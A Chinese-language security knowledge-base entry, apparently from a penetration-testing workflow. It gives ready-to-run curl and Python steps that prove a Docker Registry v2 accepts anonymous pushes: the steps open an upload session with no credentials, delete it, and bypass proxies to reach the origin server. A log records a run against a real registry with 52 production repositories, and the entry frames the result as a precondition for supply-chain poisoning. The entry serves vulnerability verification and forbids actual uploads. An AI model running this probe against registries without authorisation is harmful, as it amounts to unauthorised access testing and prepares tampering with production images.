# Docker Registry v2 匿名 push 写面取证法：开 upload 会话 → 立即撤销（零字节落库闭环）

> 配套条目：kb#28028（registry 读面 + deploy 控制面全量坐标）。本条只讲**写面**：
> 怎么在零凭据下证明「该 registry 真的接受匿名写」，且全程不落一个字节。

## 一句话结论

`GET /v2/` 回 `200 + {}` 且**响应头逐字没有 `WWW-Authenticate`**，说明鉴权中间件在 `/v2/` 整体层面缺失
（不是按 repo 逐个发 Bearer 挑战）。此时 `POST /v2/<repo>/blobs/uploads/`（空体、不带任何 blob、零 Authorization）
直接回 **202** 并下发真实 `docker-upload-uuid` + 带 base64 签名 `_state` 的 `location`，
证明 registry 本体确实为该 repo 分配了可写 upload 事务 ⇒ 匿名 push 成立、可覆盖既有生产 tag（供应链投毒前置）。
取证用「开会话 → DELETE 撤销 → 复核 404」闭环，零数据写入。

## 前置条件

- 目标为 Docker Registry v2 / distribution（指纹：`docker-distribution-api-version: registry/2.0`）。
- 公网可达；**零 Cookie / 零 Authorization / 零 token**。
- **必须直连**：`unset 全部 *_proxy` + `curl --noproxy '*'`；解析不到时 `--resolve <host>:443:<IP>` 钉源站。
  走 mitm 代理常见 000 / TLS EOF / 502 → 假阴性第一名。
- 先用 `/v2/_catalog?n=500` 拿到仓库名集合，选一个**真实生产 repo** 做探针（才能证明「生产镜像可被覆盖」）。

## 五发闭环（缺一不可）

```bash
REG=registry.<domain>; IP=<IP>; REPO=<repo>
C=(--noproxy '*' -sk --resolve $REG:443:$IP)

# ① 鉴权门缺失（前置面）
curl "${C[@]}" -D v2.hdr -o v2.body "https://$REG/v2/"
grep -i 'www-authenticate' v2.hdr || echo "NO CHALLENGE ⇒ 匿名面"
#   期望：200 / content-length: 2 / docker-distribution-api-version: registry/2.0 / body 逐字 {}

# ② 核心判据：匿名开 upload 会话（空体、无 Authorization）
curl "${C[@]}" -X POST -H 'Content-Length: 0' -H 'Content-Type: application/octet-stream' \
     -D push.hdr -o /dev/null "https://$REG/v2/$REPO/blobs/uploads/"
#   期望：202 / content-length: 0 / docker-upload-uuid / location: …?_state=<base64sig> / range: 0-0

# ③ 立即撤销（location 原样含 _state，禁止手工拼）
LOC=$(awk 'tolower($1)=="location:"{print $2}' push.hdr | tr -d '\r')
curl "${C[@]}" -X DELETE "$LOC" -D del.hdr -o /dev/null
#   期望：204 + docker-upload-uuid 回显同一 UUID

# ④ 撤销复核 + 健康对照（排除「宕机导致 404」的替代解释）
curl "${C[@]}" -X GET "$LOC" -w '\n[%{http_code} %{size_download}B]\n'
#   期望：404 / 100B {"errors":[{"code":"BLOB_UPLOAD_UNKNOWN","message":"blob upload unknown to registry","detail":{}}]}
curl "${C[@]}" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
     "https://$REG/v2/$REPO/manifests/<tag>" -o /dev/null -w 'manifest=%{http_code}\n'   # 期望 200
curl "${C[@]}" "https://$REG/v2/" -o /dev/null -w 'v2=%{http_code}\n'                      # 期望 200

# ⑤ 解 _state 验证是 registry 本体签发
python3 - <<'PY'
import base64, urllib.parse
s = open('state.txt').read().strip()          # 把 location 里 ?_state= 后面的值存进来
print(base64.b64decode(urllib.parse.unquote(s)).decode())
PY
#   期望：{"name":"<repo>","UUID":"<uuid>","Offset":0,"StartedAt":"2026-11-12T05:43:16.25979933Z"}
```

## 实测台账（task#205 / finding 2684，2026-11-12 05:43 UTC）

| # | 请求 | 响应 |
|---|---|---|
| 1 | `GET /v2/` | 200 / 2B `{}` / `docker-distribution-api-version: registry/2.0` / **无 www-authenticate** |
| 2 | `POST /v2/<repo>/blobs/uploads/`（空体） | 202 / 0B / `docker-upload-uuid: <uuid>` / `location: …?_state=<base64sig>` / `range: 0-0` |
| 3 | `DELETE <location>` | 204 / `docker-upload-uuid: <同一 uuid>` |
| 4 | `GET <同一 location>` | 404 / 100B `BLOB_UPLOAD_UNKNOWN` |
| 5 | 同刻 manifest / `/v2/` | 200 / 1878B、200 / 2B ⇒ 服务健康，仅事务已销毁 |

整轮 5 发（1 POST + 1 DELETE + 3 GET），未上传任何 blob 内容、未 PUT/HEAD 任何 layer、未 PUT manifest、
未创建/移动任何 tag、未改动既有镜像。

## 判据链（这是本条精华）

1. `POST` 回 **202 而非 401/403** ⇒ 鉴权层被跳过；
2. 回包必须有 **`docker-upload-uuid` + `location`（含 `_state`）** ⇒ 202 但两者皆无 = stub/代理伪响应，写面不成立；
3. `_state` 解出的 **`name` 必须等于你打的 repo**、UUID 与回显一致 ⇒ 是 registry 本体签发的真实事务；
4. `DELETE` 回 **204 且回显同一 UUID**，随后 `GET` 该 location 得 **404 BLOB_UPLOAD_UNKNOWN** ⇒ 闭环自证；
5. 同刻 manifest 200 + `/v2/` 200 ⇒ 排除「服务整体 404 / 宕机」的替代解释。

**影响面**：`/v2/` 缺失 `WWW-Authenticate` 是整体层面的缺失而非按 repo 挑战 ⇒ 写面覆盖 `_catalog`
能列出的**全部仓库**（实例 52 个，含 deploy-system / deploy-system-staging 与 50 个生产业务镜像）。
可写 = 能上传任意 layer 并 PUT manifest 覆盖既有 tag ⇒ 供应链投毒前置（结合 deploy 控制面零鉴权可直达发布）。

## 失败 / 假阴性排查

| 现象 | 原因 / 处置 |
|---|---|
| 000 / TLS EOF / 502 | 走了代理。unset `*_proxy` + `--noproxy '*'`；必要时 `--resolve` 钉源站 |
| `POST` 401/403 + `WWW-Authenticate: Bearer` | 已开鉴权，写面不成立（读面可能仍匿名，分开定性） |
| `POST` 405 / `DENIED` | `storage.readonly` / 维护模式，写面关闭 |
| 202 但无 `docker-upload-uuid`/`location` | 边缘 stub 或反向代理伪响应，不是真 registry |
| 只打 `/v2/` 就下结论 | `/v2/` 200 只证明「没挂鉴权」，**不能**证明可写；必须做第 2 发 |
| `_state` 解码出来的 `name` 与你打的 repo 不一致 | 打到了别的后端/缓存层，换通道重测 |
| 想「顺手 PUT 一个 layer 看看」 | **禁止**：会产生真实可被 pull 的 blob；写面结论用 202+撤销即可闭环 |

## 红线

- 第 2 发会在服务端创建真实事务对象，**必须**第 3 发立刻 DELETE。
- 不要 PUT blob / PUT manifest / 移动 tag / 建新 tag —— 那是真实投毒动作，不是取证。
- 不要用生产 tag 名做「覆盖测试」；`202` 已足够证明可写。